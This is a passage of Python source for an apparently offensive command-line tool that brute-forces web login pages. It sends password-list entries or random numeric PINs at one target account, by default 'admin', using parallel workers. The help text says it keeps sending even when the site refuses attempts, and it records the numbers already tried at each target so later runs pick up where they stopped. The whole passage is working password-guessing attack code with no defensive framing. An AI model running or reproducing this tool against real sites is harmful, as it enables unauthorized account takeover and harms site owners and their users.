    _common_args(p, "The page must have exactly one password field. One wrong "
                    "password is sent first to learn what rejection looks like; "
                    "every value is then sent, even if the site starts refusing "
                    "attempts. Set --redirect to the page a successful login lands "
                    "on and only that redirect counts; leave it blank to judge by "
                    "status, size and the failure word instead.")
    p.add_argument("--list", default="", help="a file, one password per line")
    p.add_argument("--count", type=int, default=50,
                   help="how many entries to try; 0 means the whole list")
    a = p.parse_args(argv)

    values = lines_from(a.list, COMMON_PASSWORDS) if a.list else list(COMMON_PASSWORDS)
    if a.count:
        values = values[:a.count]
    if not values:
        log("err", "that list is empty - nothing to try")
        return 1
    return _run_attempts(norm_url(a.url), a, iter(values),
                         f"passlist ({len(values)} value(s))")


@register("random", "website",
          "try random numbers, or a passlist, against one login page",
          "szn random <url> [--mode form|direct] [--source numbers|passlist] "
          "[--length 6] [--list file] [--count 100] [--user admin] [--workers 8] "
          "[--redirect /dashboard] [--output file]",
          aliases=("randbf", "numbf"),
          params=(
              Param("login page", "", "text",
                    "the full address, e.g. https://site.com/login"),
              Param("send as", "--mode", "choice",
                    "form: read the login box and carry its hidden fields. "
                    "direct: always POST the value straight at the url, nothing read",
                    "form", ("form", "direct")),
              Param("user field", "--user-field", "text",
                    "the field name the account goes in; blank sends no account",
                    when=lambda v: v.get("send as") == "direct"),
              Param("values from", "--source", "choice",
                    "random numbers, or words from a passlist", "numbers",
                    ("numbers", "passlist")),
              Param("length", "--length", "int",
                    "how many digits each number has", 6,
                    when=lambda v: v.get("values from") == "numbers"),
              Param("wordlist", "--list", "text",
                    "a text file, one password per line; blank uses the built-in list",
                    when=lambda v: v.get("values from") == "passlist"),
              Param("how many", "--count", "int",
                    "how many values to try; 0 means the whole list, or never stop", 100),
              Param("user name", "--user", "text",
                    "the account to try; a page with no user field ignores it", "admin"),
              Param("redirect to", "--redirect", "text",
                    "the address a successful login lands on, e.g. /dashboard; "
                    "'any' accepts any redirect; blank means do not check"),
              Param("wait between", "--delay", "float",
                    "seconds between attempts; raise it if the site throttles", 0.0),
              Param("at a time", "--workers", "int",
                    "how many attempts run at once; 8 is the default, 1 is one "
                    "at a time", 8),
              Param("save to", "--output", "text",
                    "where the report goes; a .json path saves json, anything "
                    "else saves one '[value] accepted' line per attempt"),
          ))
def cmd_random(argv):
    p = _parser("random",
                "Ask how to send and which values to try, then send each at one "
                "login page. form reads the login box and carries its hidden "
                "fields; direct posts the value straight at the url.")
    _common_args(p, "form needs a page with exactly one password field. direct reads "
                    "nothing - it posts --pass-field (default: password) at the url. "
                    "One wrong password is sent first to learn what rejection looks "
                    "like; every value is then sent, even if the site starts refusing "
                    "attempts. Set --redirect to the page a successful login lands on "
                    "and only that redirect counts; leave it blank to judge by status, "
                    "size and the failure word instead.")
    p.add_argument("--mode", choices=("form", "direct"), default="form",
                   help="form: parse the login box, carry its hidden fields and "
                        "follow its method. direct: always POST the value straight "
                        "at the url, carrying nothing")
    p.add_argument("--source", choices=("numbers", "passlist"), default="numbers",
                   help="numbers: random digits only. passlist: the lines of a list")
    p.add_argument("--length", type=int, default=6,
                   help="digits per password (numbers only)")
    p.add_argument("--list", default="",
                   help="a file, one password per line (passlist only)")
    p.add_argument("--count", type=int, default=100,
                   help="how many values to try; 0 means the whole list, or never stop")
    a = p.parse_args(argv)

    length = max(1, a.length)
    limit = max(0, a.count)
    target = norm_url(a.url)

    if a.source == "passlist":
        values = lines_from(a.list, COMMON_PASSWORDS) if a.list else list(COMMON_PASSWORDS)
        if limit:
            values = values[:limit]
        if not values:
            log("err", "that list is empty - nothing to try")
            return 1
        return _run_attempts(target, a, iter(values),
                             f"passlist ({len(values)} value(s))")

    seen_path = _seen_path(target, length)
    taken = _load_seen(seen_path)
    space = 10 ** length
    recycle = len(taken) >= space
    if recycle:
        # Every number in this space has already been sent at this target. The
        # count is still owed, so the record starts over - nothing repeats until
        # the space is walked through again.
        taken = set()

    def gen():
        # Never the same number twice while the space lasts: every value that is
        # actually sent lands in a per-target file, and the next run picks up
        # where this one stopped instead of resending the first hundred.
        used = set(taken)
        made = 0
        while limit == 0 or made < limit:
            if len(used) >= space:
                # The whole space is spent. Asking for more values than the
                # space holds is the only way to get here; start the space over
                # rather than come up short of the count.
                used.clear()
            value = _fresh_number(space, length, used)
            if not value:
                return
            used.add(value)
            made += 1
            yield value

    notes = []
    if recycle:
        notes.append(f"every {space:,} {length}-digit number(s) were already tried "
                     f"here - the record starts over")
    elif taken:
        notes.append(f"{len(taken):,} number(s) already tried against this target - "
                     f"skipped")
    if limit > space:
        notes.append(f"only {space:,} distinct {length}-digit number(s) exist - the "
                     f"space starts over after that")
    note = "  |  ".join(notes)
    scope = f"{limit} value(s)" if limit else "until stopped"
    return _run_attempts(target, a, gen(),
                         f"random {length}-digit ({scope})",
                         remember=lambda vals: _remember(seen_path, vals, recycle),
                         note=note)
